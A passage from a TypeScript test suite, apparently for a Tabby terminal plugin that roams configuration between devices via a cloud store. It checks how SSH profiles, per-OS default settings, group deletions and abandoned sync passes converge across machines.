    expect(a.config.profiles[0].name).toBe('renamed')
    expect(b.config.profiles[0].name).toBe('renamed')
    expect(store.doc().data.profiles[0].name).toBe('renamed')
  })

  it('still converges when Tabby always rewrites a value it is given', async () => {
    const { store, a, b } = await converged()
    b.config.profiles[0].name = 'Renamed'
    await b.sync()
    a.afterWrite = c => { c.profiles[0].name = c.profiles[0].name.toLowerCase() }
    await a.sync(); await b.sync(); await a.sync(); await b.sync()
    expect(a.engine.status).toBe('synced')
    expect([a.config.profiles[0].name, b.config.profiles[0].name]).toEqual(['renamed', 'renamed'])
    const puts = store.puts
    await a.sync(); await b.sync()
    expect(store.puts).toBe(puts)
  })

  it('keeps a profile\'s type when saved SSH defaults carry it, and restores it where a cloud copy lost it', async () => {
    const store = new MemoryStore()
    // Tabby's SSH default settings are saved with `type: ssh`, so the reduced defaults of every SSH profile carry it.
    const defaults = () => ({ id: '', type: 'ssh', name: '', group: '', icon: '', options: { port: 22 } })
    const a = new Device('A', store, { profiles: [{ id: 'p1', type: 'ssh', name: 'prod', options: { host: 'h' } }] })
    const b = new Device('B', store, {}, 'win32')
    a.profileDefaults = defaults; b.profileDefaults = defaults
    await a.sync(); await b.sync()
    expect(b.config.profiles[0].type).toBe('ssh')
    expect(store.doc().data.profiles[0].type).toBe('ssh')

    // The cloud copy and B's profile without `type`, as 0.5.3 left them; A still has it locally.
    const doc = store.doc()
    delete doc.data.profiles[0].type
    store.body = Buffer.from(JSON.stringify(doc)); store.etag = '"damaged"'
    delete a.config.profiles[0].type
    await a.sync(); await b.sync()
    expect(b.config.profiles[0].type).toBeUndefined()
    a.config.profiles[0].type = 'ssh'
    await a.sync(); await b.sync()
    expect(b.config.profiles[0].type).toBe('ssh')
  })

  it('sends profiles as Tabby stored them, since WinSCP reads a jump host\'s user from the stored profile', async () => {
    const store = new MemoryStore()
    // "Save as profile" stores every option (tabby-terminal tabContextMenu.ts); SSHService.getWinSCPURI reads them without defaults.
    const sshDefaults = () => ({ id: '', type: '', name: '', group: '', icon: '', options: { host: '', port: 22, user: 'root', privateKeys: [], jumpHost: null } })
    const bastion = { id: 'ssh:custom:bastion:1', type: 'ssh', name: 'bastion', group: '', icon: '', options: { host: 'bastion.example.com', port: 22, user: 'root', privateKeys: [], jumpHost: null } }
    const a = new Device('A', store, { profiles: [clone(bastion)] })
    const b = new Device('B', store, {}, 'win32')
    a.profileDefaults = sshDefaults; b.profileDefaults = sshDefaults
    await a.sync(); await b.sync()
    expect(b.config.profiles[0]).toEqual(bastion)
    const puts = store.puts
    await a.sync(); await b.sync()
    expect(store.puts).toBe(puts)
  })

  it('leaves an unchanged cloud profile as the cloud has it, even where this device reads a value as its default', async () => {
    const store = new MemoryStore()
    const ssh = (port: number) => () => ({ id: '', type: '', name: '', group: '', icon: '', options: { port } })
    const a = new Device('A', store, { profiles: [{ id: 'p1', type: 'ssh', name: 'prod', options: { host: 'h' } }, { id: 'p2', type: 'ssh', name: 'dev', options: { host: 'd' } }] })
    const b = new Device('B', store, {})
    // On B's Tabby version the default port is 2200, so B's explicit port 22 equals A's default.
    a.profileDefaults = ssh(22); b.profileDefaults = ssh(2200)
    await a.sync(); await b.sync(); await a.sync()
    b.config.profiles[0].options.port = 22
    await b.sync(); await a.sync()
    a.config.profiles[1].name = 'dev-renamed'
    await a.sync(); await b.sync()
    expect(b.config.profiles[0].options).toEqual({ host: 'h', port: 22 })
    expect(store.doc().data.profiles[0].options.port).toBe(22)
  })

  it('reads a profile an older version uploaded with Tabby\'s fills as unchanged', async () => {
    const store = new MemoryStore()
    const defaults = () => ({ id: '', type: '', name: '', group: '', icon: '', options: { port: 22, privateKeys: [], scripts: [] } })
    const seed = new Device('old', store, { profiles: [{ id: 'p1', type: 'ssh', name: 'prod', options: { host: 'h', port: 22, privateKeys: [], scripts: [] }, group: '', icon: '' }] })
    await seed.sync()
    const a = new Device('A', store, { profiles: [{ id: 'p1', type: 'ssh', name: 'prod', options: { host: 'h' } }] })
    a.profileDefaults = defaults
    await a.sync()
    const puts = store.puts
    const writes = a.writes
    await a.sync(); await a.sync()
    expect([store.puts, a.writes]).toEqual([puts, writes])
  })

  it('abandons a check that hangs, and that check writes nothing if it resumes later', async () => {
    const { store, a } = await converged()
    a.engine.passTimeoutMs = 50
    a.config.profiles.push({ id: 'p9', name: 'late' })
    let release: () => void = () => undefined
    store.beforeGet = () => new Promise<void>(r => { release = r })
    const puts = store.puts
    await a.engine.reconcile()
    expect(a.engine.status).toBe('error')
    expect(a.engine.message).toContain('abandoned')
    release()
    await new Promise(r => setTimeout(r, 20))
    expect(store.puts).toBe(puts)
    await a.engine.reconcile()
    expect(a.engine.status).toBe('synced')
    expect(store.doc().data.profiles.map((p: any) => p.id)).toContain('p9')
  })

  it('logs nothing from an abandoned check that resumes later', async () => {
    const { store, a, b } = await converged()
    b.config.profiles[0].name = 'prod-b'
    await b.sync()
    a.config.profiles[0].name = 'prod-a'
    a.engine.passTimeoutMs = 50
    let release: () => void = () => undefined
    store.beforeGet = () => new Promise<void>(r => { release = r })
    await a.engine.reconcile()
    const logs = a.logs.length
    release()
    await new Promise(r => setTimeout(r, 20))
    expect(a.logs.slice(logs)).toEqual([])
    await a.engine.reconcile()
    expect(a.logs.slice(logs).filter(l => l.includes('both changed'))).toHaveLength(1)
  })

  it('moves this device\'s own profiles to Ungrouped when another device deletes their group', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { groups: [{ id: 'g1', name: 'Lab' }], profiles: [{ id: 's1', type: 'ssh', name: 'one', group: 'g1' }] })
    const b = new Device('B', store, { profiles: [{ id: 'serial:custom:board', type: 'serial', name: 'board', group: 'g1', options: { port: 'COM3' } }] }, 'win32')
    await a.sync(); await b.sync(); await a.sync()
    // Tabby's deleteProfileGroup drops the group and ungroups its profiles.
    a.config.groups = []
    delete a.config.profiles[0].group
    await a.sync(); await b.sync()
    expect(b.config.groups ?? []).toEqual([])
    expect(b.config.profiles.map((p: any) => [p.name, p.group])).toEqual([['board', undefined], ['one', undefined]])
  })

  it('roams SSH profile defaults that equal Tabby\'s, since Tabby reads profileDefaults whole', async () => {
    const store = new MemoryStore()
    // tabby-core configDefaults.yaml: profileDefaults is __nonStructural with ssh.disableDynamicTitle: true.
    const tabby = { profileDefaults: { __nonStructural: true, ssh: { disableDynamicTitle: true } } }
    const a = new Device('A', store, { profileDefaults: { ssh: { disableDynamicTitle: true }, telnet: { disableDynamicTitle: true } } })
    const b = new Device('B', store, { profileDefaults: { ssh: { disableDynamicTitle: true } } }, 'win32')
    a.defaults = tabby; b.defaults = tabby
    await a.sync(); await b.sync(); await a.sync()
    expect(b.config.profileDefaults).toEqual({ ssh: { disableDynamicTitle: true }, telnet: { disableDynamicTitle: true } })
  })

  it('never roams the plugin blacklist, which could disable this plugin everywhere', async () => {
    const store = new MemoryStore()
    const a = new Device('A', store, { enableWelcomeTab: false, pluginBlacklist: ['tabby-config-roam'] })
    const b = new Device('B', store, { pluginBlacklist: ['tabby-serial'] })
    await a.sync(); await b.sync(); await a.sync()
    expect(b.config.pluginBlacklist).toEqual(['tabby-serial'])
    expect(b.config.enableWelcomeTab).toBe(false)
    expect(store.doc().data.pluginBlacklist).toBeUndefined()
  })

  it('keeps a cloud value that this device only reads as its own default, as with a default changed between Tabby versions', async () => {
    const store = new MemoryStore()
    // Same OS, two Tabby versions: the newer one changed the cursor and scroll-up defaults.
    const older = new Device('older', store, { terminal: { fontSize: 14 }, hotkeys: { paste: ['⌘-V'] } })
    const newer = new Device('newer', store, { terminal: { fontSize: 14 }, hotkeys: { paste: ['⌘-V'] } })
    older.defaults = { terminal: { cursor: 'beam' }, hotkeys: { 'scroll-up': ['⌥-PageUp'] } }
    newer.defaults = { terminal: { cursor: 'block' }, hotkeys: { 'scroll-up': ['⇧-PageUp'] } }
    await newer.sync(); await older.sync(); await newer.sync()
    newer.config.terminal.cursor = 'beam'
    newer.config.hotkeys['scroll-up'] = ['⌥-PageUp']
    await newer.sync(); await older.sync()
    older.config.terminal.fontSize = 16
    older.config.hotkeys.paste = ['⌘-⇧-V']
    await older.sync(); await newer.sync()
    expect(newer.config.terminal).toEqual({ fontSize: 16, cursor: 'beam' })
    expect(newer.config.hotkeys).toEqual({ paste: ['⌘-⇧-V'], 'scroll-up': ['⌥-PageUp'] })
  })

  describe('settings whose Tabby default differs by OS', () => {
    // Tabby's real defaults (tabby-terminal, tabby-core configDefaults.windows.yaml).
    const DEF: Record<string, any> = {
      darwin: { terminal: { rightClick: 'menu', pasteOnMiddleClick: true, copyOnSelect: false, identification: null } },
      win32: { terminal: { rightClick: 'clipboard', pasteOnMiddleClick: false, copyOnSelect: true, identification: 'wt' } },
    }
    const KEEP = new Set(['terminal.rightClick', 'terminal.pasteOnMiddleClick', 'terminal.copyOnSelect', 'terminal.identification'])
    const dev = (name: string, store: MemoryStore, platform: 'darwin' | 'win32', terminal: Record<string, any> = {}) => {
      const d = new Device(name, store, { terminal: { fontSize: 14, ...terminal } }, platform)
      d.defaults = DEF[platform]
      d.osDependent = KEEP
      return d
    }
    // A settings-UI edit: Tabby deletes the key when the value equals this OS's default.
    const ui = (d: Device, k: string, v: unknown) => {
      d.config.terminal = { ...d.config.terminal, [k]: v }
      if (DEF[d.platform].terminal[k] === v) delete d.config.terminal[k]
    }
    const eff = (d: Device, k: string) => d.config.terminal?.[k] !== undefined ? d.config.terminal[k] : DEF[d.platform].terminal[k]
    const rounds = async (...ds: Device[]) => { for (let i = 0; i < 3; i++) for (const d of ds) await d.sync() }

    it('keeps each OS\'s choice when the other OS edits a neighbouring setting', async () => {
      const store = new MemoryStore()
      const mac = dev('mac', store, 'darwin')
      const win = dev('win', store, 'win32')
      await rounds(mac, win)
      ui(mac, 'rightClick', 'clipboard')
      await rounds(mac, win)
      ui(win, 'pasteOnMiddleClick', true)
      await rounds(win, mac)
      ui(mac, 'fontSize', 16)
      await rounds(mac, win)
      expect([eff(mac, 'rightClick'), eff(win, 'rightClick')]).toEqual(['clipboard', 'clipboard'])
      expect([eff(mac, 'pasteOnMiddleClick'), eff(win, 'pasteOnMiddleClick')]).toEqual([true, true])
      const puts = store.puts
      await rounds(mac, win)
      expect(store.puts).toBe(puts)
    })

    it('roams a change across OSes, including a reset to this OS\'s own default', async () => {
      const store = new MemoryStore()
      const mac = dev('mac', store, 'darwin')
      const win = dev('win', store, 'win32')
      await rounds(mac, win)
      ui(win, 'rightClick', 'paste')
      await rounds(win, mac)
      expect(eff(mac, 'rightClick')).toBe('paste')
      ui(win, 'rightClick', 'clipboard')
      await rounds(win, mac)
      expect(eff(mac, 'rightClick')).toBe('clipboard')
    })

    it('forgets what it agreed on when the cloud is re-created, so its untouched defaults do not override a choice', async () => {
      const store = new MemoryStore()
      const mac = dev('mac', store, 'darwin')
      const win = dev('win', store, 'win32')
      await rounds(mac, win)
      // Agree on rightClick, then Windows goes back to its own default (Tabby then stores nothing).
      ui(win, 'rightClick', 'paste'); await rounds(win, mac)
      ui(win, 'rightClick', 'clipboard'); await rounds(win, mac)
      await mac.engine.clearCloud()
      ui(mac, 'rightClick', 'paste')
      await win.sync(); await rounds(mac, win)
      expect([eff(mac, 'rightClick'), eff(win, 'rightClick')]).toEqual(['paste', 'paste'])
    })

    it('leaves untouched settings at each OS\'s default, and a joining device keeps its explicit choice', async () => {
      const store = new MemoryStore()
      const win = dev('win', store, 'win32')
      await win.sync()
      const mac = dev('mac', store, 'darwin', { rightClick: 'paste' })
      await rounds(mac, win)
      expect(eff(mac, 'rightClick')).toBe('paste')
      expect(eff(win, 'rightClick')).toBe('paste')
      expect([eff(win, 'copyOnSelect'), eff(win, 'identification')]).toEqual([true, 'wt'])
      expect([eff(mac, 'copyOnSelect'), eff(mac, 'identification')]).toEqual([false, null])
    })
  })
})
